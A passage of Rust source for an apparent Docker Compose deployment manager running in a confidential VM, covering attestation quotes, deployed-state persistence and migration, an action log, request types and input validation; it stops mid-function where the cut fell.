use anyhow::{anyhow, Context, Result};
use axum::{
    body::Body,
    extract::{Path as AxumPath, Query, State},
    http::{HeaderMap, StatusCode},
    response::{IntoResponse, Response},
    routing::{get, post},
    Json, Router,
};
use jiff::{SignedDuration, Timestamp};
use futures::stream::Stream;
use serde::{Deserialize, Serialize};
use sha2::Digest;
use std::{
    collections::{BTreeMap, BTreeSet, HashMap, VecDeque},
    future::Future,
    path::{Path, PathBuf},
    pin::Pin,
    process::Command,
    sync::{Arc, Mutex as StdMutex, RwLock as StdRwLock},
    task::{Context as TaskContext, Poll},
    time::Duration,
};
use subtle::ConstantTimeEq;
use tokio::{
    io::{AsyncBufReadExt, BufReader},
    process::Command as AsyncCommand,
    sync::{Mutex, OnceCell, RwLock},
};
use tracing::{debug, error, info, warn};

mod env_overrides;
mod launcher_restart;
mod tls;

// --- Vendored dstack client (lightweight, avoids pulling in alloy) ---
// Based on dstack-sdk 0.1.2, same pattern as tee-attestation-server

mod dstack {
    use anyhow::Result;
    use dstack_sdk_types::dstack::GetQuoteResponse;
    use hex::encode as hex_encode;
    use http_client_unix_domain_socket::{ClientUnix, Method};
    use reqwest::Client;
    use serde::{de::DeserializeOwned, Serialize};
    use serde_json::{json, Value};
    use std::env;

    #[derive(Debug)]
    enum ClientKind {
        Http,
        Unix,
    }

    fn get_endpoint() -> String {
        if let Ok(sim_endpoint) = env::var("DSTACK_SIMULATOR_ENDPOINT") {
            return sim_endpoint;
        }
        const SOCKET_PATHS: &[&str] = &["/var/run/dstack/dstack.sock", "/var/run/dstack.sock"];
        for path in SOCKET_PATHS {
            if std::path::Path::new(path).exists() {
                return path.to_string();
            }
        }
        SOCKET_PATHS[0].to_string()
    }

    pub struct DstackClient {
        base_url: String,
        endpoint: String,
        client: ClientKind,
    }

    impl DstackClient {
        pub fn new() -> Self {
            let endpoint = get_endpoint();
            let (base_url, client) = match endpoint {
                ref e if e.starts_with("http://") || e.starts_with("https://") => {
                    (e.to_string(), ClientKind::Http)
                }
                _ => ("http://localhost".to_string(), ClientKind::Unix),
            };
            DstackClient {
                base_url,
                endpoint,
                client,
            }
        }

        async fn send_rpc_request<S: Serialize, D: DeserializeOwned>(
            &self,
            path: &str,
            payload: &S,
        ) -> Result<D> {
            match &self.client {
                ClientKind::Http => {
                    let client = Client::new();
                    let url = format!(
                        "{}/{}",
                        self.base_url.trim_end_matches('/'),
                        path.trim_start_matches('/')
                    );
                    let res = client
                        .post(&url)
                        .json(payload)
                        .header("Content-Type", "application/json")
                        .send()
                        .await?
                        .error_for_status()?;
                    Ok(res.json().await?)
                }
                ClientKind::Unix => {
                    let mut unix_client = ClientUnix::try_new(&self.endpoint).await?;
                    let res = unix_client
                        .send_request_json::<_, _, Value>(
                            path,
                            Method::POST,
                            &[("Content-Type", "application/json"), ("Host", "dstack")],
                            Some(payload),
                        )
                        .await?;
                    Ok(res.1)
                }
            }
        }

        pub async fn get_quote(&self, report_data: Vec<u8>) -> Result<GetQuoteResponse> {
            if report_data.is_empty() || report_data.len() > 64 {
                anyhow::bail!("invalid report data length");
            }
            let hex_data = hex_encode(&report_data);
            let data = json!({ "report_data": hex_data });
            let response: Value = self.send_rpc_request("/GetQuote", &data).await?;
            Ok(serde_json::from_value::<GetQuoteResponse>(response)?)
        }
    }
}

// --- Application State ---

fn actions_file(work_dir: &Path) -> PathBuf {
    work_dir.join("actions.json")
}

fn load_actions_from_disk(work_dir: &Path) -> Vec<DeploymentAction> {
    match std::fs::read_to_string(actions_file(work_dir)) {
        Ok(content) => serde_json::from_str(&content).unwrap_or_else(|e| {
            error!(error = %e, "actions.json is corrupt, starting with empty log");
            Vec::new()
        }),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => Vec::new(),
        Err(e) => {
            error!(error = %e, "Failed to read actions.json, starting with empty log");
            Vec::new()
        }
    }
}

/// A single deployed tag/file/commit tuple for one Compose project.
///
/// Used both for the in-memory per-project state and as the on-disk
/// `deployed.json` record. All fields are `Option` + `skip_serializing_if` so a
/// record carrying only some fields (e.g. a legacy single-tuple) round-trips
/// without injecting nulls.
#[derive(Clone, Serialize, Deserialize, Default, PartialEq, Debug)]
struct DeployedRecord {
    #[serde(skip_serializing_if = "Option::is_none")]
    tag: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    commit: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    file: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    file_sha256: Option<String>,
}

/// Per-project deployed state: the `current` (last-successful) deploy plus the
/// `previous` (last-known-good before it), so the external reconciler can read a
/// rollback target. `previous` is omitted (serialized as absent) until the first
/// successful re-deploy rotates a `current` into it.
#[derive(Clone, Serialize, Deserialize, Default, PartialEq, Debug)]
struct ProjectDeployed {
    current: DeployedRecord,
    #[serde(skip_serializing_if = "Option::is_none")]
    previous: Option<DeployedRecord>,
}

/// The default Compose project name a legacy single-tuple `deployed.json`
/// migrates into. Matches the historical working-directory basename default
/// (`/app/work` -> `work`); see `compose_project_name`.
const LEGACY_PROJECT_KEY: &str = "work";

/// Persisted per-project deployed state, written to `deployed.json`.
///
/// Post-#46 a CVM can run N Compose projects, so /version must report deployed
/// state PER project rather than collapsing to one global tuple. Written ONLY
/// after a compose_up stream completes successfully (so a failed attempt never
/// overwrites the last good deploy), and read once at startup.
///
/// On-disk format is a JSON object keyed by project name:
/// `{"<project>": {"current": {...}, "previous": {...}|absent}}`. A pre-existing
/// LEGACY single-tuple `deployed.json` (`{"tag":...,"file":...}`) is migrated
/// into `projects["work"].current` with `previous` absent — see
/// `load_deployed_state`.
#[derive(Clone, Serialize, Deserialize, Default, PartialEq, Debug)]
struct DeployedState {
    #[serde(flatten)]
    projects: std::collections::BTreeMap<String, ProjectDeployed>,
}

fn deployed_version_file(work_dir: &Path) -> PathBuf {
    work_dir.join("deployed.json")
}

/// Load the per-project deployed state from `deployed.json`.
///
/// Accepts BOTH the new per-project map format and the LEGACY single-tuple
/// format written before this change. A legacy tuple is migrated into
/// `projects["work"].current` (previous absent), since `work` was the only
/// project that could exist pre-#46. A corrupt/unreadable file is ignored
/// (empty state), exactly as the single-tuple loader did.
fn load_deployed_state(work_dir: &Path) -> DeployedState {
    let content = match std::fs::read_to_string(deployed_version_file(work_dir)) {
        Ok(c) => c,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return DeployedState::default(),
        Err(e) => {
            error!(error = %e, "Failed to read deployed.json, ignoring");
            return DeployedState::default();
        }
    };
    parse_deployed_state(&content).unwrap_or_else(|| {
        error!("deployed.json is corrupt, ignoring");
        DeployedState::default()
    })
}

/// Parse `deployed.json` content, accepting the new per-project map OR a legacy
/// single-tuple. Returns `None` only when the content is neither (corrupt).
fn parse_deployed_state(content: &str) -> Option<DeployedState> {
    // Try the new per-project map first. A legacy single-tuple
    // (`{"tag":...}`) would deserialize here as a project named "tag" whose
    // value is a string — which fails the ProjectDeployed shape — so the map
    // parse rejects legacy input rather than silently mis-keying it.
    if let Ok(state) = serde_json::from_str::<DeployedState>(content) {
        // An empty `{}` legitimately parses as the new empty map; a legacy
        // tuple with only e.g. `{"tag":"v1"}` would NOT (string value), so we
        // can trust this branch for the new format.
        if !state.projects.is_empty() || content.trim() == "{}" {
            return Some(state);
        }
    }
    // Fall back to the legacy single-tuple, migrating it into `work`.
    if let Ok(legacy) = serde_json::from_str::<DeployedRecord>(content) {
        if legacy != DeployedRecord::default() {
            let mut projects = std::collections::BTreeMap::new();
            projects.insert(
                LEGACY_PROJECT_KEY.to_string(),
                ProjectDeployed { current: legacy, previous: None },
            );
            return Some(DeployedState { projects });
        }
        // Empty legacy record (`{}`) -> empty state.
        return Some(DeployedState::default());
    }
    None
}

/// Persist the per-project deployed state to `deployed.json`, synchronously, via
/// a temp-file + atomic rename. Deliberately blocking (std::fs): the compose_up
/// completion path calls this BEFORE emitting the terminal `done` event so the
/// write is durable before the client is told the deploy succeeded — a detached
/// async write could lose to an immediate restart. The file is tiny.
fn persist_deployed_state(work_dir: &Path, state: &DeployedState) -> std::io::Result<()> {
    let json = serde_json::to_string(state)
        .map_err(|e| std::io::Error::new(std::io::ErrorKind::InvalidData, e))?;
    let tmp = work_dir.join("deployed.json.tmp");
    std::fs::write(&tmp, &json)?;
    std::fs::rename(&tmp, deployed_version_file(work_dir))?;
    Ok(())
}

/// Best-effort migration source for installs that predate `deployed.json`:
/// derive a `DeployedRecord` from the most recent `compose_up` in the legacy
/// action log. Legacy actions carry no success/failure outcome, so this is only
/// used to seed `deployed.json` once when it's missing. The result lands in the
/// `work` project (legacy installs only ran the single default project).
fn deployed_version_from_actions(actions: &[DeploymentAction]) -> Option<DeployedRecord> {
    actions
        .iter()
        .rev()
        .find(|a| a.action == "compose_up")
        .map(|a| DeployedRecord {
            tag: a.tag.clone(),
            commit: a.commit.clone(),
            file: a.file.clone(),
            file_sha256: a.file_sha256.clone(),
        })
}

fn migration_marker_file(work_dir: &Path) -> PathBuf {
    work_dir.join(".deployed-version-migrated")
}

/// One-shot legacy migration for `deployed.json`.
///
/// Installs that predate `deployed.json` (upgraded in place via the launcher
/// hot-swap) have an `actions.json` but no `deployed.json`, so the first restart
/// would otherwise blank /version. Backfill it once from the latest `compose_up`.
///
/// This MUST be one-shot. `compose_up` actions are recorded optimistically,
/// before the stream succeeds and with no persisted outcome — so on a host
/// running THIS code, a failed first deploy leaves such an action but no
/// `deployed.json`. Backfilling on every `deployed.json`-absent boot would then
/// resurrect that failed attempt as the deployed version. A marker file makes
/// the action-log backfill happen only on the very first boot after upgrade:
/// on a fresh install that boot precedes any `compose_up` (nothing to backfill),
/// so a later failed deploy is never picked up.
///
/// Returns the backfilled version (if any) to also seed in memory. The marker is
/// written once the migration has been handled; if the persist fails it is left
/// unwritten so the next boot retries.
fn migrate_legacy_deployed_version(
    work_dir: &Path,
    actions: &[DeploymentAction],
) -> Option<DeployedState> {
    let marker = migration_marker_file(work_dir);
    if marker.exists() {
        return None;
    }
    let result = deployed_version_from_actions(actions).map(|current| {
        let mut projects = std::collections::BTreeMap::new();
        projects.insert(
            LEGACY_PROJECT_KEY.to_string(),
            ProjectDeployed { current, previous: None },
        );
        DeployedState { projects }
    });
    if let Some(ref v) = result {
        if let Err(e) = persist_deployed_state(work_dir, v) {
            error!(error = %e, "Failed to backfill deployed.json; will retry next boot");
            return result; // don't write the marker — retry on next boot
        }
        info!("Backfilled deployed.json from action log (one-shot legacy migration)");
    }
    // Mark migration done so a later failed compose_up (pre-outcome action, no
    // deployed.json) is never backfilled. Best-effort.
    if let Err(e) = std::fs::write(&marker, b"1") {
        error!(error = %e, "Failed to write deployed-version migration marker");
    }
    result
}

async fn persist_actions_to_disk(work_dir: &Path, actions: &[DeploymentAction]) -> std::io::Result<()> {
    let json = canonicalize_actions(actions);
    let tmp = work_dir.join("actions.json.tmp");
    tokio::fs::write(&tmp, &json).await?;
    tokio::fs::rename(&tmp, actions_file(work_dir)).await?;
    Ok(())
}

/// Canonicalize actions to a deterministic JSON string for SHA-256 hashing.
///
/// Rules (must match Python: `json.dumps(actions, sort_keys=True,
/// separators=(",",":"), ensure_ascii=False)`):
/// - JSON array of objects, compact (no whitespace)
/// - Object keys sorted alphabetically
/// - Null-valued and empty-array keys omitted
/// - UTF-8 encode, then SHA-256
///
/// Contract: all DeploymentAction values are strings. Adding numeric fields
/// (especially floats) would break cross-language hash reproducibility due to
/// divergent number formatting between Rust, Python, and JS.
fn canonicalize_actions(actions: &[DeploymentAction]) -> String {
    let mut value = serde_json::to_value(actions).expect("DeploymentAction serialization is infallible");
    sort_json_keys(&mut value);
    serde_json::to_string(&value).expect("DeploymentAction serialization is infallible")
}

fn sort_json_keys(value: &mut serde_json::Value) {
    match value {
        serde_json::Value::Object(map) => {
            let mut entries: Vec<(String, serde_json::Value)> = map
                .iter()
                .map(|(k, v)| (k.clone(), v.clone()))
                .collect();
            entries.sort_by(|a, b| a.0.cmp(&b.0));
            for entry in entries.iter_mut() {
                sort_json_keys(&mut entry.1);
            }
            let mut sorted = serde_json::Map::new();
            for (k, v) in entries {
                sorted.insert(k, v);
            }
            *map = sorted;
        }
        serde_json::Value::Array(arr) => {
            for v in arr.iter_mut() {
                sort_json_keys(v);
            }
        }
        _ => {}
    }
}

#[derive(Clone, Serialize, Deserialize, Default)]
struct DeploymentAction {
    timestamp: String,
    action: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    tag: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    commit: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    file: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    file_sha256: Option<String>,
    #[serde(skip_serializing_if = "Vec::is_empty", default)]
    services: Vec<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    container: Option<String>,
    /// For the `compose_manager_started` action: digest (repo@sha256:…) of the
    /// image this compose-manager is itself running. Recorded at startup so the
    /// running version is part of the action log that is hashed into the
    /// attestation quote's report_data (see `attestation_report`).
    #[serde(skip_serializing_if = "Option::is_none")]
    image: Option<String>,
}

/// Tracks the currently-running mutating docker/compose operation (if any)
/// for observability and nicer 409 Conflict error messages.
#[derive(Clone, Debug, Serialize)]
struct InFlightOp {
    action: String,
    started_at: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    tag: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    file: Option<String>,
    #[serde(skip_serializing_if = "Vec::is_empty", default)]
    services: Vec<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    container: Option<String>,
}

/// Error returned when a mutating docker operation is already in progress.
#[derive(Debug)]
struct ComposeLockBusy;

/// RAII guard that holds the compose lock and clears `in_flight` metadata on Drop.
/// This ensures `in_flight` is always cleaned up regardless of how the guard
/// goes out of scope — early returns, handler completion, or NdjsonStream drop.
struct ComposeGuard {
    _inner: tokio::sync::OwnedMutexGuard<()>,
    in_flight: Arc<StdMutex<Option<InFlightOp>>>,
}

impl Drop for ComposeGuard {
    fn drop(&mut self) {
        if let Ok(mut guard) = self.in_flight.lock() {
            *guard = None;
        }
        info!(action = "compose_op", "Released compose lock");
    }
}

struct AppState {
    /// Accepted bearer tokens. Parsed from `BEARER_TOKEN` (comma-separated) so
    /// multiple tokens can be active at once during a rotation.
    bearer_tokens: Vec<String>,
    github_owner: String,
    github_repo_name: String,
    /// Base URL of the GitHub REST API (`GITHUB_API_BASE`). Not configurable;
    /// tests point it at a local server.
    github_api_base: url::Url,
    /// Base URL that compose files are downloaded from (`GITHUB_RAW_BASE`). Not
    /// configurable either.
    github_raw_base: url::Url,
    /// Default branch of the repository, looked up on first use and kept for
    /// the life of the process.
    default_branch: OnceCell<String>,
    min_tag_age_hours: i64,
    work_dir: PathBuf,
    env_files: Vec<String>,
    /// Slack incoming-webhook URL for ops notifications. `None` disables
    /// notifications entirely (best-effort feature — staging/dev stay quiet).
    slack_webhook_url: Option<String>,
    /// Human label identifying this CVM/host in notifications, e.g. "gpu23".
    /// Sourced from the `INSTANCE_LABEL` env var (templated to the ansible
    /// inventory hostname). Empty string falls back to "unknown-host".
    instance_label: String,
    /// Per-project deployed state ({current, previous} per Compose project).
    /// Drives the additive `projects` map on /version. The 4 `deployed_*`
    /// fields below mirror the LAST-written project's `current` so the existing
    /// top-level /version fields stay byte-identical on single-project CVMs.
    ///
    /// These use a SYNC `std::sync::RwLock` (not the tokio one): they are also
    /// written from `NdjsonStream::poll_next` — a sync `Stream::poll_next` where
    /// `.await` is illegal and `blocking_write` would panic on the runtime. The
    /// critical sections are tiny in-memory swaps never held across an `.await`.
    deployed_projects: StdRwLock<std::collections::BTreeMap<String, ProjectDeployed>>,
    deployed_tag: StdRwLock<Option<String>>,
    deployed_commit: StdRwLock<Option<String>>,
    deployed_file: StdRwLock<Option<String>>,
    deployed_file_sha256: StdRwLock<Option<String>>,
    actions: RwLock<Vec<DeploymentAction>>,
    http: reqwest::Client,
    /// Mutual-exclusion lock for mutating docker/compose operations.
    /// Uses `try_lock` semantics — concurrent requests receive HTTP 409.
    compose_lock: Arc<Mutex<()>>,
    /// Metadata about the currently-running operation (for 409 messages & /status).
    in_flight: Arc<StdMutex<Option<InFlightOp>>>,
    /// Digest (repo@sha256:…) of the image THIS compose-manager process runs,
    /// resolved once at startup. Surfaced by /version and recorded as the
    /// `compose_manager_started` action so it is bound into attestation.
    running_image: Option<String>,
}

impl AppState {
    /// Try to acquire the compose lock. Returns `Ok(ComposeGuard)` if the lock was
    /// available, or `Err(ComposeLockBusy)` if another operation is in progress.
    /// The returned `ComposeGuard` clears `in_flight` on Drop.
    async fn try_acquire_compose_lock(
        self: &Arc<Self>,
        action: &str,
        tag: Option<String>,
        file: Option<String>,
        services: Vec<String>,
        container: Option<String>,
    ) -> Result<ComposeGuard, ComposeLockBusy> {
        match self.compose_lock.clone().try_lock_owned() {
            Ok(guard) => {
                *self.in_flight.lock().expect("in_flight mutex poisoned") = Some(InFlightOp {
                    action: action.to_string(),
                    started_at: timestamp_now(),
                    tag: tag.clone(),
                    file,
                    services,
                    container,
                });
                info!(action = action, tag = ?tag, "Acquired compose lock");
                Ok(ComposeGuard {
                    _inner: guard,
                    in_flight: self.in_flight.clone(),
                })
            }
            Err(_) => {
                let in_flight = self.in_flight.lock().ok().and_then(|guard| guard.clone());
                error!(action = action, in_flight = ?in_flight, "Compose lock busy — rejecting request");
                Err(ComposeLockBusy)
            }
        }
    }

    /// Build a 409 Conflict error message describing the currently in-flight operation.
    async fn conflict_message(&self) -> String {
        let in_flight = self.in_flight.lock().ok().and_then(|guard| guard.clone());
        format!(
            "another docker operation is already in progress: {}",
            in_flight.map(|op| op.action).unwrap_or_else(|| "unknown".into())
        )
    }
}

// --- API Types ---

#[derive(Serialize)]
struct StatusResponse {
    status: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    tag: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    commit: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    file: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    file_sha256: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    output: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    exit_code: Option<i32>,
    #[serde(skip_serializing_if = "Option::is_none")]
    error: Option<String>,
    /// Running compose-manager image digest (repo@sha256:…); populated by /version.
    #[serde(skip_serializing_if = "Option::is_none")]
    image: Option<String>,
    /// Per-project deployed state ({current, previous}), populated by /version
    /// only. Additive: omitted entirely when empty so every other response and
    /// the single-project /version top-level fields stay byte-identical.
    #[serde(skip_serializing_if = "std::collections::BTreeMap::is_empty", default)]
    projects: std::collections::BTreeMap<String, ProjectDeployed>,
}

#[derive(Serialize)]
struct OperationStatusResponse {
    status: String,
    in_flight: Option<InFlightOp>,
}

type ApiResult = (StatusCode, Json<StatusResponse>);

fn ok(tag: Option<String>) -> ApiResult {
    (StatusCode::OK, Json(StatusResponse { status: "ok".into(), tag, commit: None, file: None, file_sha256: None, output: None, exit_code: None, error: None, image: None, projects: Default::default() }))
}

fn ok_output(output: String) -> ApiResult {
    (StatusCode::OK, Json(StatusResponse { status: "ok".into(), tag: None, commit: None, file: None, file_sha256: None, output: Some(output), exit_code: None, error: None, image: None, projects: Default::default() }))
}

fn ok_systemctl(output: String, exit_code: Option<i32>) -> ApiResult {
    (StatusCode::OK, Json(StatusResponse { status: "ok".into(), tag: None, commit: None, file: None, file_sha256: None, output: Some(output), exit_code, error: None, image: None, projects: Default::default() }))
}

fn err(code: StatusCode, msg: impl Into<String>) -> ApiResult {
    (code, Json(StatusResponse { status: "error".into(), tag: None, commit: None, file: None, file_sha256: None, output: None, exit_code: None, error: Some(msg.into()), image: None, projects: Default::default() }))
}

fn err_response(code: StatusCode, msg: impl Into<String>) -> Response {
    let body = serde_json::to_string(&StatusResponse {
        status: "error".into(),
        tag: None,
        commit: None,
        file: None,
        file_sha256: None,
        output: None,
        exit_code: None,
        error: Some(msg.into()),
        image: None,
        projects: Default::default(),
    })
    .unwrap();
    Response::builder()
        .status(code)
        .header("Content-Type", "application/json")
        .body(Body::from(body))
        .unwrap()
}

/// 200 OK with an arbitrary JSON body. Used by the read-only host-observability
/// endpoints whose shapes don't fit `StatusResponse`.
fn json_ok(value: serde_json::Value) -> Response {
    Response::builder()
        .status(StatusCode::OK)
        .header("Content-Type", "application/json")
        .body(Body::from(value.to_string()))
        .unwrap()
}

#[derive(Deserialize)]
struct ComposeRequest {
    tag: String,
    #[serde(default)]
    file: Option<String>,
    #[serde(default)]
    services: Vec<String>,
    #[serde(default)]
    env: HashMap<String, String>,
    #[serde(default)]
    force_recreate: bool,
    /// Optional per-call Compose project override. When omitted, the project is
    /// the working-directory basename default (unchanged behavior). When set, it
    /// must already be canonical (lowercase `[a-z0-9_-]`, no leading
    /// non-alphanumerics) and is validated (reserved `work`/`dstack` and
    /// non-canonical names rejected) so the control plane can scope each model
    /// under its own project. See `resolve_compose_project`.
    #[serde(default)]
    project: Option<String>,
    /// PLAN-only mode. When true, simulate the `up` with docker compose's global
    /// `--dry-run` and report what WOULD recreate, WITHOUT applying anything.
    /// Genuinely read-only: no action recorded, no deployed_* / deployed.json
    /// write, nothing written to the work directory, nothing pulled/built/
    /// spawned. Lets automation see the per-service config-hash recreate
    /// verdict (which file_sha256 cannot predict) before SIGTERMing a model
    /// mid-warmup. Honors all scoping fields (tag/file/project/services/env/
    /// force_recreate) so the plan reflects what a real apply with the same
    /// body would do. See `compose_up`.
    #[serde(default)]
    dry_run: bool,
    /// Pre-materialize artifacts (pull images + run in-CVM `build:` + download
    /// weights via the compose file's model-downloader service) WITHOUT
    /// activating, so the OLD model keeps serving and GPU idle at cutover is
    /// near-zero. Runs the up prologue + `pull` + `build` phases and STOPS
    /// before `up`. Records a DISTINCT lower-privilege `compose_stage` action
    /// (NOT compose_up) and never writes deployed state (staging activates
    /// nothing, so recording compose_up / flipping deployed state would make
    /// /version + the attested log LIE about what is running). Emits a terminal
    /// additive `staged` NDJSON line listing the landed image digests. Weight
    /// download is the compose file's EXISTING model-downloader service,
    /// selected via `services` with platform-controlled `HF_HUB_OFFLINE` in
    /// `env` — no separate downloader trigger. See `compose_up`.
    #[serde(default)]
    materialize_only: bool,
}

#[derive(Deserialize)]
struct ComposeDownRequest {
    tag: String,
    #[serde(default)]
    file: Option<String>,
    #[serde(default)]
    volumes: bool,
    #[serde(default)]
    services: Vec<String>,
    #[serde(default)]
    env: HashMap<String, String>,
    /// Optional per-call Compose project override; see `ComposeRequest::project`.
    #[serde(default)]
    project: Option<String>,
}

#[derive(Deserialize)]
struct CleanRequest {
    #[serde(default)]
    volumes: bool,
    #[serde(default)]
    images: bool,
    #[serde(default)]
    containers: bool,
}

/// What to remove for the named model in `POST /docker/evict`.
#[derive(Deserialize, Default, Clone, Copy, PartialEq, Eq, Debug)]
#[serde(rename_all = "lowercase")]
enum EvictTarget {
    /// Only the downloaded HF weights subtree (`hub/models--org--repo`). Default.
    #[default]
    Weights,
    /// Only the best-effort compile/kernel caches for this model.
    Cache,
    /// Both weights and best-effort caches.
    Both,
}

/// Selective, per-model eviction request. Removes ONLY the named model's
/// on-disk subtree(s) from the shared HuggingFace cache volume — never the
/// whole volume (cf. `/docker/clean`, which blindly prunes everything).
#[derive(Deserialize)]
struct EvictRequest {
    /// HF repo id, e.g. `zai-org/GLM-5.2-FP8`. Maps to `hub/models--org--repo`.
    model: String,
    #[serde(default)]
    target: EvictTarget,
    /// Override the autodetected cache volume name (handles the `huggingface_cache`
    /// vs. `hugginface_cache` typo and project-prefixed forms automatically).
    #[serde(default)]
    cache_volume: Option<String>,
}

#[derive(Deserialize, Default)]
struct LogsRequest {
    #[serde(default)]
    file: Option<String>,
    /// Match the explicit project used by compose/up and compose/down.
    #[serde(default)]
    project: Option<String>,
    #[serde(default = "default_tail")]
    tail: u32,
    #[serde(default)]
    services: Vec<String>,
}

fn default_tail() -> u32 {
    100
}

#[derive(Deserialize)]
struct RestartRequest {
    container: String,
}

// --- Env var validation ---

fn is_valid_env_key(key: &str) -> bool {
    if key.is_empty() {
        return false;
    }
    let mut chars = key.chars();
    let first = chars.next().unwrap();
    if !first.is_ascii_alphabetic() && first != '_' {
        return false;
    }
    chars.all(|c| c.is_ascii_alphanumeric() || c == '_')
}

fn validate_env_vars(env: &HashMap<String, String>) -> Result<(), String> {
    for (key, value) in env {
        if !is_valid_env_key(key) {
            return Err(format!("invalid env var key: '{}' (must match [A-Za-z_][A-Za-z0-9_]*)", key));
        }
        if value.contains('\n') || value.contains('\r') {
            return Err(format!("env var '{}' value must not contain newlines", key));
        }
    }
    Ok(())
}

fn write_temp_env_file(work_dir: &Path, env: &HashMap<String, String>) -> Result<PathBuf> {
    use rand::RngCore;
    let mut bytes = [0u8; 8];
    rand::thread_rng().fill_bytes(&mut bytes);
    let path = work_dir.join(format!(".env.tmp.{}", hex::encode(bytes)));
    std::fs::write(&path, env_file_content(env)).context("Failed to write temp env file")?;
    Ok(path)
}

/// The request's `env` map as the body of a Compose `--env-file`.
fn env_file_content(env: &HashMap<String, String>) -> String {
    env.iter()
        .map(|(k, v)| format!("{}={}", k, v))
        .collect::<Vec<_>>()
        .join("\n")
}

/// The files of a plan-only (`dry_run`) request. They live in a private
/// directory under the system temp dir, so planning writes nothing into the
/// work directory. The directory is removed when this value is dropped.
struct PlanFiles {
    dir: PathBuf,
    /// The fetched compose file.
    compose_file: PathBuf,
    /// The request's `env`, when it has any.
    env_file: Option<PathBuf>,
    /// Directory the compose file occupies on a real apply, relative to the
    /// work directory (`.` for a top-level file). Passed to Compose as
    /// `--project-directory` so relative paths in the file resolve as they do
    /// on a real apply.
    project_dir: String,
}

impl Drop for PlanFiles {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.dir);
    }
}

/// Compose arguments of a plan-only run: `up_args` as a real apply runs them,
/// behind the global `--project-directory` flag (it must precede the
/// subcommand).
fn plan_phase_args<'a>(plan: &'a PlanFiles, up_args: &[&'a str]) -> Vec<&'a str> {
    let mut args = vec!["--project-directory", plan.project_dir.as_str()];
    args.extend_from_slice(up_args);
    args
}

/// Writes the inputs of a plan-only request to a new private directory under
/// the system temp dir. `file` goes through the same name checks as on a real
/// apply.
fn stage_plan_files(
    work_dir: &Path,
    file: &str,
    content: &str,
    env: &HashMap<String, String>,
) -> Result<PlanFiles, String> {
    stage_plan_files_in(&std::env::temp_dir(), work_dir, file, content, env)
}

/// `stage_plan_files` with the temp dir given. Refuses a temp dir that is
/// inside `work_dir`, so the plan files are never written there.
fn stage_plan_files_in(
    tmp_root: &Path,
    work_dir: &Path,
    file: &str,
    content: &str,
    env: &HashMap<String, String>,
) -> Result<PlanFiles, String> {
    use std::io::Write;
    use std::os::unix::fs::{DirBuilderExt, OpenOptionsExt};

    safe_target_path(work_dir, file)?;
    let (project_dir, name) = file.rsplit_once('/').unwrap_or((".", file));

    let tmp_root = std::fs::canonicalize(tmp_root)
        .map_err(|e| format!("Failed to resolve temp dir: {}", e))?;
    // The work directory may not exist yet; then nothing can be inside it.
    if std::fs::canonicalize(work_dir).is_ok_and(|work| tmp_root.starts_with(work)) {
        return Err("Failed to stage plan files: temp dir is inside the work dir".into());
    }
    let dir = tmp_root.join(format!("compose-manager-plan-{:016x}", rand::random::<u64>()));
    if dir.to_str().is_none() {
        return Err("Failed to stage plan files: temp dir path is not valid UTF-8".into());
    }
    std::fs::DirBuilder::new()
        .mode(0o700)
        .create(&dir)
        .map_err(|e| format!("Failed to create plan dir: {}", e))?;
    // From here on the directory is removed on every return path.
    let mut plan = PlanFiles {
        compose_file: dir.join(name),
        env_file: None,
        project_dir: project_dir.to_string(),
        dir,
    };

    let write_private = |path: &Path, body: &str| -> Result<(), String> {
        std::fs::OpenOptions::new()
            .write(true)
            .create_new(true)
            .mode(0o600)
            .open(path)
            .and_then(|mut f| f.write_all(body.as_bytes()))
            .map_err(|e| format!("Failed to write plan file: {}", e))
    };
    write_private(&plan.compose_file, content)?;
    if !env.is_empty() {
        // The compose file name never starts with a dot, so this cannot clash.
        let env_file = plan.dir.join(".env.plan");
        write_private(&env_file, &env_file_content(env))?;
        plan.env_file = Some(env_file);
    }
    Ok(plan)
}

fn parse_record_timestamp(value: &str) -> Option<Timestamp> {
    value.parse().ok()
}

/// Action and restart records use an explicit UTC offset and groups of three fractional digits.
fn timestamp_now() -> String {
    let now = Timestamp::now();
    let nanos = now.subsec_nanosecond();
    let digits = match nanos {
        0 => 0,
        n if n % 1_000_000 == 0 => 3,
        n if n % 1_000 == 0 => 6,
        _ => 9,
    };
    format!("{:.digits$}", now.display_with_offset(jiff::tz::Offset::UTC))
}

// --- GitHub ---

#[derive(Deserialize)]
struct GitHubCommit {
    sha: String,
    commit: GitHubCommitDetail,
}

#[derive(Deserialize)]
struct GitHubCommitDetail {
    committer: GitHubCommitter,
}

#[derive(Deserialize)]
struct GitHubCommitter {
    date: Timestamp,
}

struct TagInfo {
    commit_date: Timestamp,
    commit_sha: String,
}

impl From<GitHubCommit> for TagInfo {
    fn from(commit: GitHubCommit) -> Self {
        TagInfo { commit_date: commit.commit.committer.date, commit_sha: commit.sha }
    }
}

const GITHUB_API_BASE: &str = "https://api.github.com/";
const GITHUB_RAW_BASE: &str = "https://raw.githubusercontent.com/";

/// `<api base>/repos/<owner>/<repo>` followed by `segments`, each pushed as one
/// path segment.
fn repo_api_url<'a>(state: &AppState, segments: impl IntoIterator<Item = &'a str>) -> Result<url::Url> {
    let mut url = state.github_api_base.clone();
    {
        let mut seg = url.path_segments_mut().map_err(|_| anyhow!("cannot-be-a-base url"))?;
        seg.pop_if_empty().push("repos").push(&state.github_owner).push(&state.github_repo_name);
        for s in segments {
            seg.push(s);
        }
    }
